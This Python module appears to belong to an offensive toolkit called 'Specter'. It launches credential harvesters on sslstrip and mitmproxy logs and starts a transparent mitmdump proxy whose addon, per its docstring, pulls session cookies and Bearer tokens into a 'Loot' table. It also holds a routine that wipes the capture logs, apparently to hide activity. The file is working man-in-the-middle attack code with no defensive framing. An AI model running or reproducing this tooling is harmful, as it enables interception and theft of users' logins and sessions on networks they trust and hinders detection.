"""
consumers.py — Post-capture processors (credential harvesters, log parsers, etc.)
"""
import logging
import os
import subprocess

import sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from config import PACKAGES_DIR, LOG_DIR

logger = logging.getLogger(__name__)


class harvester:
    """Launches the HTTP credential harvester subprocess."""

    def httpHarvester(self, feed: str) -> int:
        """
        Start the HTTP credential harvester watching *feed* (a log file path).

        Args:
            feed: Path to the sslstrip / mitmproxy log file to parse.

        Returns:
            PID of the launched harvester process.
        """
        script = os.path.join(PACKAGES_DIR, "harvester", "http_cred_harvester.py")
        logger.info("Starting HTTP credential harvester on feed: %s", feed)
        process = subprocess.Popen(["python3", script, feed])
        logger.info("Harvester started with PID %d", process.pid)
        return process.pid

    def purgeLogs(self) -> None:
        """Clear all capture log files."""
        logs = [
            os.path.join(PACKAGES_DIR, "sslstrip.log"),
            os.path.join(PACKAGES_DIR, "harvester.log"),
            os.path.join(LOG_DIR,      "specter.log"),
        ]
        for path in logs:
            try:
                with open(path, "w"):
                    pass
                logger.info("Purged log: %s", path)
            except OSError as exc:
                logger.warning("Could not purge %s: %s", path, exc)


class tokenHarvester:
    """
    Launches the session-token harvester as a standalone mitmdump process.

    The token harvester (token_harvester.py) runs as a mitmproxy addon that
    intercepts responses from the transparent proxy, extracts session cookies
    and Bearer tokens, and writes them directly to the Specter Loot table.

    It operates on its own mitmdump instance so it can run in parallel with
    the credential harvester without log-file contention.
    """

    def start(self, proxy_port: str = "10001") -> int:
        """
        Start mitmdump with the token harvester addon.

        Args:
            proxy_port: Port to listen on (default 10001 — use a separate
                        iptables rule to redirect traffic here alongside the
                        main sslstrip proxy on 10000).

        Returns:
            PID of the launched mitmdump process.
        """
        import sys as _sys
        addon = os.path.join(PACKAGES_DIR, "harvester", "token_harvester.py")

        # Resolve CA cert config if available
        try:
            import config as _cfg
            ca_cert = getattr(_cfg, "MITM_CA_CERT", "")
            ca_key  = getattr(_cfg, "MITM_CA_KEY",  "")
        except Exception:
            ca_cert = ca_key = ""

        cmd = [
            "mitmdump",
            "--mode",        "transparent",
            "--listen-port", str(proxy_port),
            "--ssl-insecure",
            "--scripts",     addon,
            "--set",         "stream_large_bodies=1",
        ]

        if ca_cert and ca_key and os.path.exists(ca_cert) and os.path.exists(ca_key):
            cmd += ["--certs", f"*={ca_cert}"]
            logger.info("Token harvester using operator CA cert: %s", ca_cert)

        logger.info(
            "Starting token harvester (mitmdump) on port %s with addon %s",
            proxy_port, addon,
        )
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
        )
        logger.info("Token harvester started with PID %d", process.pid)
        return process.pid

